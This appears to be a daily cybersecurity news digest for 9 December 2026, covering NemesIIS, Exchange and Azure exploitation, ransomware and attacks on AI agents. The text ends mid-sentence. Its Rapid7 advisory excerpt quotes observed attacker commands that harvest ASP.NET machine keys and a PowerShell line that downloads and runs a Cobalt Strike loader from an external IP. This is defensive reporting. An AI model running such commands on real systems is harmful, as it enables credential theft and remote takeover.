# SentryDigest

Clean Markdown twin of the current SentryDigest cybersecurity briefing.

- Canonical URL: https://sentrydigest.ricomanifesto.com/
- Issue Date: 2026-12-09
- Issue URL: https://sentrydigest.ricomanifesto.com/archive/2026-12-09/
- Last Updated: 2026-12-09T21:10:05.647Z
- Items: 45
- Machine Snapshot: https://sentrydigest.ricomanifesto.com/digest-bundle.json
- Prior Coverage (30d): https://sentrydigest.ricomanifesto.com/connections-30d.json
- Exploitation Signals (14d): https://sentrydigest.ricomanifesto.com/cve-signals.json
- CVE Discovery Leads: https://sentrydigest.ricomanifesto.com/cve-discovery-leads.json
- RSS Feed: https://sentrydigest.ricomanifesto.com/feed.xml
- LLM Context Index: https://sentrydigest.ricomanifesto.com/llms.txt

## Source Health Summary

- Configured sources: 20
- Enabled sources: 20
- Contributing sources: 11

- Krebs on Security: active (1 items)
- The Hacker News: active (12 items)
- Bleeping Computer: active (13 items)
- Dark Reading: active (5 items)
- CISA Cybersecurity Advisories: quiet (quiet for 1d, last contributed 2026-12-08T12:00:00.000Z)
- Google Project Zero: quiet (quiet for 16d, last contributed 2026-11-23T08:00:00.000Z)
- Microsoft Security: quiet (quiet for 1d, last contributed 2026-12-08T19:31:32.000Z)
- Cloudflare Security: active (1 items)
- Trail of Bits: quiet (quiet for 1d, last contributed 2026-12-08T12:00:00.000Z)
- SANS Internet Storm Center: active (4 items)
- SentinelOne Labs: quiet (quiet for 7d, last contributed 2026-12-02T14:00:03.000Z)
- Huntress: active (3 items)
- watchTowr Labs: stale (quiet for 33d, last contributed 2026-11-05T21:19:58.000Z)
- VulnCheck: quiet (quiet for 1d, last contributed 2026-12-08T00:00:00.000Z)
- SOCRadar: active (2 items)
- Rapid7: active (2 items)
- GreyNoise: active (1 items)
- Unit 42: active (1 items)
- Wiz Research: unobserved (no contribution recorded)
- Field Effect: unobserved (no contribution recorded)

## Cross-Report Context

- SentryInsight: mode `current`, report date `2026-12-09`, generated `2026-12-09T18:39:40Z`, checked `2026-12-09T21:09:53.661Z` ([https://sentryinsight.ricomanifesto.com/](https://sentryinsight.ricomanifesto.com/))
- GRCInsight: mode `current`, report date `2026-12-09`, generated `2026-12-09T12:30:31.785673Z`, checked `2026-12-09T21:09:54.239Z` ([https://grcinsight.ricomanifesto.com/](https://grcinsight.ricomanifesto.com/))
- SentrySearch: search and verification workspace ([https://sentrysearch.ricomanifesto.com/](https://sentrysearch.ricomanifesto.com/))
- Security & GRC Notes: email briefings combining active exploitation, governance shifts, and security radar ([https://newsletter.ricomanifesto.com/](https://newsletter.ricomanifesto.com/))

## Active Exploitation Signals

Signals fuse deterministic public catalogs (CISA KEV, ENISA EUVD, FIRST EPSS) with multi-source reporting velocity across the 14-day digest window. Tiers prioritize defender review and do not assert unverified compromise.

- **CVE-2026-142748** (Going Wild (Mass Exploitation)): 6 publishers (7d) | 6 in 24h | MDR: GreyNoise, Huntress, Rapid7, SOCRadar | CISA KEV | ENISA EUVD Exploited | EPSS 95.5% | CVSS 9.8 Pre-Auth | Active exploitation reported | PoC / Weaponization | Supporting items: [Huntress: Exploitation of NemesIIS (CVE-2026-142748) Targets IIS Servers Running ASP.NET](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-43711e9b8a94); [The Hacker News: Critical ASP.NET NemesIIS Flaw Draws Exploitation Attempts Just Hours After Disclosure](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-39733d752a9c); [Rapid7: NemesIIS (CVE-2026-142748): Critical Unauthenticated Remote Code Execution In Microsoft .NET Framework](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-5ce71165dfb0); [Bleeping Computer: NemesIIS flaw exposes Microsoft IIS servers to zero-click attacks](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-ad9199cb8584); [SOCRadar: NemesIIS RCE (CVE-2026-142748) Exploited in IIS and ASP.NET: Everything You Need to Know](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-0e9c7748e094)
- **CVE-2026-145693** (Going Wild (Mass Exploitation)): 3 publishers (7d) | 2 in 24h | MDR: CISA Cybersecurity Advisories, Rapid7 | CISA KEV | ENISA EUVD Exploited | EPSS 88.1% | CVSS 9.3 | Active exploitation reported | Emergency mitigation | Supporting items: [Rapid7: Patch Tuesday - December 2026](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-3e52e58bd0f5); [The Hacker News: CISA Warns of Critical Microsoft Exchange Flaw Hackers Are Exploiting to Target Email Accounts](https://sentrydigest.ricomanifesto.com/archive/2026-12-08/#reporting-cfb9986f3870); [CISA Cybersecurity Advisories: CISA Adds One Known Exploited Vulnerability to Catalog](https://sentrydigest.ricomanifesto.com/archive/2026-12-07/#reporting-0e3642a4ec95); [The Hacker News: New Microsoft Exchange Zero-Day CVE-2026-145693 Under Active Attack with No Patch Available](https://sentrydigest.ricomanifesto.com/archive/2026-12-07/#reporting-7ba5cdccf5e3)
- **CVE-2026-139934** (Going Wild (Mass Exploitation)): 3 publishers (7d) | MDR: CISA Cybersecurity Advisories, Rapid7 | CISA KEV | ENISA EUVD Exploited | EPSS 95.7% | CVSS 9.8 Pre-Auth | Active exploitation reported | Emergency mitigation | Supporting items: [Rapid7: Patch Tuesday - December 2026](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-3e52e58bd0f5); [Bleeping Computer: CISA warns of actively exploited Microsoft Azure vulnerability](https://sentrydigest.ricomanifesto.com/archive/2026-12-07/#reporting-9c2be9c0187f); [Bleeping Computer: CISA warns of Microsoft Azure vulnerability exploited in attacks](https://sentrydigest.ricomanifesto.com/archive/2026-12-07/#reporting-ec032da732ad); [CISA Cybersecurity Advisories: CISA Adds Three Known Exploited Vulnerabilities to Catalog](https://sentrydigest.ricomanifesto.com/archive/2026-12-04/#reporting-b9e90edbbeed)
- **CVE-2026-20961** (Confirmed Active Exploitation): 1 publisher (7d) | MDR: Rapid7 | EPSS 65.3% | CVSS 7.2 | Active exploitation reported | Emergency mitigation | Supporting items: [Rapid7: Patch Tuesday - December 2026](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-3e52e58bd0f5)
- **CVE-2026-135312** (Confirmed Active Exploitation): 1 publisher (7d) | MDR: Rapid7 | EPSS 56.3% | CVSS 6.8 | Active exploitation reported | Emergency mitigation | Supporting items: [Rapid7: Patch Tuesday - December 2026](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-3e52e58bd0f5)

## Briefing Items

### 1. [Bare metal host Latitude.sh breach led to customer server hacks](https://www.bleepingcomputer.com/news/security/bare-metal-host-latitudesh-breach-led-to-customer-server-hacks/)

- Source: Bleeping Computer | Published: 2026-12-09T20:57:15.000Z | Severity: Critical | Anchor: [#reporting-e796232c43d6](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-e796232c43d6) | Categories: Cloud, Data Breach
- Summary: Cloud infrastructure provider Latitude.sh was hit by a cyberattack that caused service disruption to the management platform and virtual machines…
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 2. [Open-sourcing the new security-audit skill: Built from the bugs we found and the ones we missed](https://blog.cloudflare.com/new-security-audit-skill/)

- Source: Cloudflare Security | Published: 2026-12-09T20:27:24.000Z | Severity: Monitor | Anchor: [#reporting-a09bb12f9ff0](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-a09bb12f9ff0) | Categories: AI Security, Compliance
- Summary: Our open source security-audit skill has a new version. It finds bugs that other open source tools miss, runs on any modern frontier model, and is built from everything we’ve learned finding bugs at scale.
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [GRCInsight (general report)](https://grcinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 3. [ClickFix attacks install OpenCode AI agent to steal victim’s data](https://www.bleepingcomputer.com/news/security/clickfix-attacks-install-opencode-ai-agent-to-steal-victims-data/)

- Source: Bleeping Computer | Published: 2026-12-09T20:11:08.000Z | Severity: Monitor | Anchor: [#reporting-671702f3fca8](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-671702f3fca8) | Categories: AI Security
- Summary: A ClickFix campaign targeting cryptocurrency users abuses the legitimate OpenCode app to deliver malicious instructions to AI agents through scripts installed on compromised Windows systems…
- Earlier related coverage (30d): [How Attackers Are Adapting ClickFix Into Longer Attack Chains](https://sentrydigest.ricomanifesto.com/archive/2026-12-03/#reporting-456662bd5057) (6d earlier, 2026-12-03, related: ClickFix); [ROMULUS ClickFix Attacks Deliver RAT That Can Spy on Users and Control PCs](https://sentrydigest.ricomanifesto.com/archive/2026-11-20/#reporting-e40617893cab) (19d earlier, 2026-11-20, related: ClickFix); [186 Fake AI Domains Redirect Users to ClickFix Lures, Browser Malware, and Search Hijackers](https://sentrydigest.ricomanifesto.com/archive/2026-11-12/#reporting-9d96703e2366) (27d earlier, 2026-11-12, related: ClickFix)
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 4. [NemesIIS - patch your Microsoft IIS servers immediately, (Wed, Dec 9th)](https://isc.sans.edu/diary/rss/33592)

- Source: SANS Internet Storm Center | Published: 2026-12-09T18:20:17.000Z | Severity: Elevated | Anchor: [#reporting-73fb1886a0be](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-73fb1886a0be) | Categories: Exploitation, Vulnerability
- Summary: EDIT: since the full RCE exploit is out, and this can be easily made wormable, we are raising Infocon to YELLOW.
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 5. [Threat Hunting With Cloudflare's GraphQL Analytics API, (Wed, Dec 9th)](https://isc.sans.edu/diary/rss/33594)

- Source: SANS Internet Storm Center | Published: 2026-12-09T18:12:08.000Z | Severity: Monitor | Anchor: [#reporting-f012440ab613](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-f012440ab613)
- Summary: How can you know if you are being targeted with attacks like NemesIIS if you have a CloudFlare Web Application Firewall (WAF)? Everything in this diary assumes one thing about your setup. Your site sits behind a WAF, and the origin server only accepts requests that come through it. By origin, I mean the server that actually hosts the site. Anything that tries to reach the origin on its own IP address, on another port or by any other route around the WAF gets no answer. If that is not the case yet, the GraphQL datasets will be missing whatever an attacker chooses to send directly. The techniques below lose most of their value in that situation, so it is worth closing that gap first. The What to Do section near the end explains how to close it and how to check it from the outside.
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 6. [How Agentic AI Is Changing the Healthcare Cyberthreat Landscape](https://unit42.paloaltonetworks.com/agentic-ai-healthcare-landscape/)

- Source: Unit 42 | Published: 2026-12-09T17:40:58.000Z | Severity: Monitor | Anchor: [#reporting-bf5e23c06e1b](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-bf5e23c06e1b) | Categories: AI Security
- Summary: Adversaries use agentic AI to target healthcare at machine speed. Learn how to defend clinical AI, protect patient data and close the defensive window. The post How Agentic AI Is Changing the Healthcare Cyberthreat Landscape appeared first on Unit 42.
- Earlier related coverage (30d): [One Does Not Simply Panic About Agentic AI, (Mon, Dec 7th)](https://sentrydigest.ricomanifesto.com/archive/2026-12-08/#reporting-5f020e52b9db) (2d earlier, 2026-12-08, related: Agentic)
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 7. [Russia-Linked Caspian Raven Hackers Target 36 Entities in Cyber Espionage Campaign](https://thehackernews.com/2026/12/russia-linked-caspian-raven-hackers.html)

- Source: The Hacker News | Published: 2026-12-09T17:28:54.000Z | Severity: Monitor | Anchor: [#reporting-be42a82a217a](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-be42a82a217a)
- Summary: Cybersecurity researchers have disclosed details of a cyber espionage campaign targeting energy, defense, government, and aviation organizations across Central Asia and the Caucasus. The activity, tracked by Check Point Research (CPR) under the moniker Caspian Raven, is assessed to be a Russian state-aligned operation targeting Kazakhstan, Uzbekistan, Armenia, Azerbaijan, Georgia, and Türkiye.
- Earlier related coverage (30d): [Hackers Compromise 24 Check Point Management Servers in Suspected AI-Driven Attack Campaign](https://sentrydigest.ricomanifesto.com/archive/2026-11-25/#reporting-d5f3ce6a4d9a) (14d earlier, 2026-11-25, related: Check, Point); [Hackers compromise Check Point Servers in 22 organizations](https://sentrydigest.ricomanifesto.com/archive/2026-11-24/#reporting-53f2a1acf596) (15d earlier, 2026-11-24, related: Check, Point); [Hackers Exploit PHP2Shell Flaws in Check Point Gateways to Deploy TSGA Backdoor and Wipe ESXi Files](https://sentrydigest.ricomanifesto.com/archive/2026-11-13/#reporting-69d1a63879fd) (26d earlier, 2026-11-13, related: Check, Point)
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 8. ['Dolos' AI Attack Hides Malicious Instructions Inside Images](https://www.darkreading.com/cyberattacks-data-breaches/dolos-ai-attack-malicious-instructions-images)

- Source: Dark Reading | Published: 2026-12-09T16:58:35.000Z | Severity: Monitor | Anchor: [#reporting-d061c1910498](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-d061c1910498) | Categories: AI Security
- Summary: The steganographic threat vector represents the next, obfuscated phase of prompt-injection-style attacks that can derail AI agents.
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 9. [Windows IIS2Bleed flaw lets hackers steal ASP.NET keys, gain RCE](https://www.bleepingcomputer.com/news/security/windows-iis2bleed-flaw-lets-hackers-steal-aspnet-keys-gain-rce/)

- Source: Bleeping Computer | Published: 2026-12-09T15:52:58.000Z | Severity: Elevated | Anchor: [#reporting-c9e11de9164c](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-c9e11de9164c) | Categories: Vulnerability | CVEs: CVE-2026-145705
- Summary: A new vulnerability dubbed IIS2Bleed (CVE-2026-145705) in Microsoft Windows allows unauthenticated remote attackers to read server memory and steal sensitive data, potentially leading to remote code execution (RCE) under certain IIS/ASP.NET configurations…
- Earlier related coverage (30d): [Hackers Exploit Critical ASP.NET Anti-CSRF Library Flaw Allowing Unauthenticated RCE](https://sentrydigest.ricomanifesto.com/archive/2026-11-23/#reporting-659149ed49d8) (16d earlier, 2026-11-23, related: ASP.NET)
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 10. [Linux Bug Enables Sandbox Escape in Claude Cowork](https://www.darkreading.com/vulnerabilities-threats/linux-bug-sandbox-escape-claude-cowork)

- Source: Dark Reading | Published: 2026-12-09T15:41:45.000Z | Severity: Monitor | Anchor: [#reporting-fe2405863c50](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-fe2405863c50) | Categories: AI Security
- Summary: Your AI agent can be just as useful to an attacker as it is to you, allowing them to quietly run code on your machine while you're not looking.
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 11. [What Social Engineering Attacks in 2026 Taught Us About Identity Security](https://www.bleepingcomputer.com/news/security/what-social-engineering-attacks-in-2026-taught-us-about-identity-security/)

- Source: Bleeping Computer | Published: 2026-12-09T15:01:11.000Z | Severity: Elevated | Anchor: [#reporting-b49bbd8aa9d8](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-b49bbd8aa9d8) | Categories: Identity
- Summary: Social engineering attacks in 2026 exposed weaknesses in employee identity verification, from IT support impersonation to fraudulent recruitment. Specops Software examines lessons from these attacks and how organizations can strengthen identity security across onboarding and account recovery…
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 12. [26-Year-Old glibc Flaw Could Let Local Attackers Escalate Privileges on Ubuntu and Debian](https://thehackernews.com/2026/12/26-year-old-glibc-flaw-could-let-local.html)

- Source: The Hacker News | Published: 2026-12-09T14:54:01.000Z | Severity: Elevated | Anchor: [#reporting-180c455b0154](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-180c455b0154) | Categories: Vulnerability | CVEs: CVE-2026-136270
- Summary: A flaw in the GNU C Library (glibc) that has existed since November 2000 could allow a local attacker to gain elevated privileges through setuid programs, the library's maintainers disclosed yesterday. glibc ships with major Linux distributions, and fixed packages are already out for Ubuntu and Debian. Tracked as CVE-2026-136270 (CVSS score: 7.8), the issue affects glibc versions 2.2 through…
- Handoffs: [SentryInsight (CVE analysis: CVE-2026-136270)](https://sentryinsight.ricomanifesto.com/#cve-2026-136270), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 13. [Exploitation of NemesIIS (CVE-2026-142748) Targets IIS Servers Running ASP.NET](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet)

- Source: Huntress | Published: 2026-12-09T14:30:00.000Z | Severity: Elevated | Anchor: [#reporting-43711e9b8a94](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-43711e9b8a94) | Categories: Exploitation, Vulnerability | CVEs: CVE-2026-142748
- Summary: Huntress is seeing exploitation of NemesIIS (CVE-2026-142748) on IIS servers. Here is what we observed, how to hunt for it, and what to patch.
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 14. [New TURNTAG Malware Alters Alarm and Safety Settings on Internet-Exposed Rockwell PLCs](https://thehackernews.com/2026/12/new-turntag-malware-alters-alarm-and.html)

- Source: The Hacker News | Published: 2026-12-09T14:27:04.000Z | Severity: Elevated | Anchor: [#reporting-6796bc275394](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-6796bc275394) | Categories: Malware
- Summary: Cybersecurity researchers have disclosed details of the tenth Industrial Control Systems (ICS)-focused malware that has been used to target internet-exposed Rockwell Automation programmable logic controllers (PLCs) at water, wastewater, oil and gas, and manufacturing sites at scale. The malware has been codenamed TURNTAG by Dragos, which attributed the artifact to a threat group it calls…
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 15. [Drupal Webshell Attack Builds a Microsoft 365 Phishing Page](https://www.huntress.com/blog/drupal-webshell-attack)

- Source: Huntress | Published: 2026-12-09T14:00:00.000Z | Severity: Elevated | Anchor: [#reporting-36195e8de2e5](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-36195e8de2e5) | Categories: Identity
- Summary: Drupal admin login led to a fake module, a webshell, and a Microsoft 365 AiTM phishing page on the victim's own site. See the chain and how to stop it.
- Earlier related coverage (30d): [Drupal warns of new site takeover flaw exploited in attacks](https://sentrydigest.ricomanifesto.com/archive/2026-11-27/#reporting-319bafb516c2) (12d earlier, 2026-11-27, related: Drupal); [Drupal Patches Critical Installer Flaw That Could Give Unauthenticated Attackers Control of Sites](https://sentrydigest.ricomanifesto.com/archive/2026-11-19/#reporting-88c544823e0d) (20d earlier, 2026-11-19, related: Drupal); [Drupal Warns of New Highly Critical Site Takeover Vulnerability Under Active Exploitation](https://sentrydigest.ricomanifesto.com/archive/2026-11-26/#reporting-61e3be14c2b6) (13d earlier, 2026-11-26, related: Drupal)
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 16. [Researchers Chain Four gVisor Flaws to Escape Container Sandbox and Gain Host Root](https://thehackernews.com/2026/12/researchers-chain-four-gvisor-flaws-to.html)

- Source: The Hacker News | Published: 2026-12-09T12:40:00.000Z | Severity: Elevated | Anchor: [#reporting-e0e092095812](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-e0e092095812) | Categories: Cloud, Vulnerability
- Summary: Four vulnerabilities in gVisor, the open-source sandbox created by Google to run untrusted code, let a malicious container image break out and run code as root on the host machine, researchers at the vulnerability discovery platform Xint said yesterday. The escape worked in gVisor's default configuration, and the last fix was shipped last week. Operators who run untrusted containers on gVisor…
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 17. [Microsoft resolves SQL Server issues caused by Windows updates](https://www.bleepingcomputer.com/news/microsoft/microsoft-resolves-sql-server-issues-caused-by-windows-updates/)

- Source: Bleeping Computer | Published: 2026-12-09T11:56:28.000Z | Severity: Elevated | Anchor: [#reporting-2ac9dec25972](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-2ac9dec25972) | Categories: Vulnerability
- Summary: Microsoft has fixed a known issue that triggers SQL Server performance and stability problems after installing Windows updates released since the October 2026 Patch Tuesday…
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [GRCInsight (cited in current report)](https://grcinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 18. [The Top 5 Predictions for AI Penetration Testing in 2027](https://thehackernews.com/2026/12/the-top-5-predictions-for-ai.html)

- Source: The Hacker News | Published: 2026-12-09T11:30:00.000Z | Severity: Elevated | Anchor: [#reporting-bfb90c4e807a](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-bfb90c4e807a) | Categories: AI Security, Exploitation
- Summary: For most of the past decade, enterprises could treat penetration testing as an annual checkpoint because their infrastructure changed slowly enough for a once-a-year snapshot to stay roughly accurate. That is no longer true. As the gap between discovery and exploitation narrows to three days or less, that mismatch shows why security teams need greater validation capabilities and continual…
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 19. [Critical ASP.NET NemesIIS Flaw Draws Exploitation Attempts Just Hours After Disclosure](https://thehackernews.com/2026/12/critical-aspnet-nemesiis-flaw-draws.html)

- Source: The Hacker News | Published: 2026-12-09T11:26:24.000Z | Severity: Critical | Anchor: [#reporting-39733d752a9c](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-39733d752a9c) | Categories: Exploitation, Vulnerability | CVEs: CVE-2026-142748
- Summary: A newly patched critical security flaw impacting classic ASP.NET is already witnessing active exploitation efforts in the wild, less than 24 hours of public disclosure. The vulnerability in question is CVE-2026-142748 (CVSS score: 9.8), a case of unauthenticated remote code execution affecting Microsoft Internet Information Services (IIS) servers that have ASP.NET enabled. .NET 5+ and .NET Core…
- Earlier related coverage (30d): [Hackers Exploit Critical ASP.NET Anti-CSRF Library Flaw Allowing Unauthenticated RCE](https://sentrydigest.ricomanifesto.com/archive/2026-11-23/#reporting-659149ed49d8) (16d earlier, 2026-11-23, related: ASP.NET)
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [GRCInsight (cited in current report)](https://grcinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 20. [Hackers Poison WordPress Plugin Notification Feeds to Plant Hidden Admin Accounts](https://thehackernews.com/2026/12/hackers-poison-wordpress-plugin.html)

- Source: The Hacker News | Published: 2026-12-09T11:07:42.000Z | Severity: Elevated | Anchor: [#reporting-73e283f9ebc9](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-73e283f9ebc9) | Categories: Supply Chain
- Summary: Cybersecurity researchers have disclosed details of a software supply chain attack targeting the ExtendThemes ecosystem by poisoning the notification feeds associated with eight WordPress plugins to run malicious JavaScript and create rogue administrator accounts. "The attackers did not modify plugin source code on WordPress.org. Instead, the threat actors poisoned the remote notification feeds…
- Earlier related coverage (30d): [WordPress Blocks Six Backdoored WP Connect Plugins Before Malicious Releases Go Live](https://sentrydigest.ricomanifesto.com/archive/2026-11-25/#reporting-da78c9293f40) (14d earlier, 2026-11-25, related: WordPress); [Hackers exploit critical WordPress WP Rocket flaw to breach sites](https://sentrydigest.ricomanifesto.com/archive/2026-11-30/#reporting-06e868b9b248) (9d earlier, 2026-11-30, related: WordPress)
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 21. [Emperador ransomware uses new SystemKiller tool to disable security](https://www.bleepingcomputer.com/news/security/emperador-ransomware-uses-new-systemkiller-tool-to-disable-security/)

- Source: Bleeping Computer | Published: 2026-12-09T11:00:00.000Z | Severity: Critical | Anchor: [#reporting-e8f6b91cd577](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-e8f6b91cd577) | Categories: Ransomware
- Summary: A relatively new ransomware group called Emperador is using a Microsoft-signed, custom tool called SystemKiller that can disable security products from 30 vendors before encrypting files…
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [GRCInsight (cited in current report)](https://grcinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 22. [Ivanti warns of max-severity ITSM remote code execution flaw](https://www.bleepingcomputer.com/news/security/ivanti-warns-of-max-severity-itsm-remote-code-execution-flaw/)

- Source: Bleeping Computer | Published: 2026-12-09T10:50:25.000Z | Severity: Elevated | Anchor: [#reporting-ce10220cd058](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-ce10220cd058) | Categories: Exploitation, Vulnerability
- Summary: ​Ivanti has patched a maximum-severity flaw in its IT Service Management (ITSM) platforms that can be exploited to gain remote code execution on unpatched systems…
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 23. [NemesIIS (CVE-2026-142748): Critical Unauthenticated Remote Code Execution In Microsoft .NET Framework](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework)

- Source: Rapid7 | Published: 2026-12-09T10:44:57.000Z | Severity: Elevated | Anchor: [#reporting-5ce71165dfb0](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-5ce71165dfb0) | Categories: Cloud, Exploitation, Identity, Vulnerability | CVEs: CVE-2026-142748
- Summary: Overview On December 8, 2026, Microsoft published a security advisory for CVE-2026-142748, a critical code injection vulnerability affecting ASP.NET on Microsoft .NET Framework. The vulnerability, dubbed NemesIIS, has a CVSSv3.1 score of 9.8 and is classified as improper control of generation of code (CWE-94). An unauthenticated attacker can send a specially crafted HTTP request to an affected application that uses ASP.NET runtime compilation, and execute code with the permissions of the web application, without user interaction. CVE-2026-142748 was added to CISA KEV on December 9, 2026. The issue is in the ASP.NET runtime compilation pipeline rather than a specific application. Microsoft notes that third-party applications and frameworks that use this pipeline may also be affected. Microsoft's CVE FAQ states that .NET 5+ and .NET Core are not affected. Searchlight Cyber separately identifies ASP.NET Core as outside the vulnerability's scope. Microsoft's December 8 advisory states that exploitation had not been detected at the time of publication, but assesses future exploitation as more likely. On December 9, GreyNoise reported in-the-wild exploitation, while Previdian and watchTowr reported exploitation attempts. Searchlight Cyber released its full technical analysis after GreyNoise's observation and VulnCheck's publication of proof-of-concept (PoC) material. According to Microsoft, specially crafted characters in a request path can escape compiler directives in source generated during ASP.NET dynamic compilation, enabling unauthenticated remote code execution against vulnerable systems. Given the critical severity, unauthenticated network attack vector, public technical details, and reported exploitation, Rapid7 recommends applying Microsoft’s security updates on an emergency basis, outside of normal patch cycles, and investigating affected internet-facing systems for signs of compromise. On December 9, Rapid7 Intelligence’s Christiaan Beek and Douglas McKee went live to discuss the vulnerability, share what they’ve seen in customer environments, and offer actionable next steps. Watch the replay on LinkedIn here. Rapid7 observed exploitation At all impacted customers, Rapid7 observed the execution of enumeration commands to confirmation exploitation: cmd /c whoami&echo RCE:&set /a <8 digits>-1 cmd /c echo NEMESIIS-RCE:-$&whoami Rapid7 observed the threat actors target machine keys on the impacted servers to establish persistence after a patch. Rapid7 observed activity after the execution of the original enumeration commands wherein a request was sent to the target endpoint which was responsible for the enumeration and collection of ASP.NET machine keys, see sample command line below: C:\Windows\System32\cmd.exe /c (echo NEMESIIStzfn900&findstr /s /i /c:machineKey C:\WINDOWS\Microsoft.NET\Framework64\v4.0.30319\Config\*.config&echo NEMESIIStzfn901&findstr /s /i /c:machineKey C:\WINDOWS\Microsoft.NET\Framework\v4.0.30319\Config\*.config&echo NEMESIIStzfn902&whoami /user&echo NEMESIIStzfn903® query HKLM\SOFTWARE\Microsoft\ASP.NET\4.0.30319.0\AutoGenKeys /s) > C:\WINDOWS\TEMP\o_yvsho6.txt 2>&1 The output file was retrieved and confirmed to hold data such as the SID of the compromised entity, along with the full AutoGenKeyV4 Machine key, which could be used for further exploitation/persistence within the target network. findstr /s /i /c:machineKey C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Config\*.config reg query HKLM\SOFTWARE\Microsoft\ASP.NET\4.0.30319.0\AutoGenKeys /s C:\Windows\TEMP\o_<6 chars>.txt Cobalt Strike deployment In some environments, Rapid7 observed the threat actor execute PowerShell to initiate a connection to a remote server: (IEX ((new-object net.webclient).downloadstring('hxxp[://]38.33.137.165:30858/Wmdrb')) Rapid7 acquired the script and observed an obfuscated loader which is designed to execute a second stage PowerShell script in memory. Rapid7 acquired the second stage payload and determined it to be a shellcode runner - responsible for injecting a Cobalt Strike beacon into the following processes: spawnto_x86 - '%windir%\\syswow64\\svchost.exe -k wksvc' pawnto_x64 - '%windir%\\sysnative\\werfault.exe' Rapid7 determined this specific beacon communicates via POST requests to the Command and Control (C2) server: 38[.]33[.1]37[.]165/Swagger/Define/ver2/v4.01/cloud/XLNZ7 and GET requests to 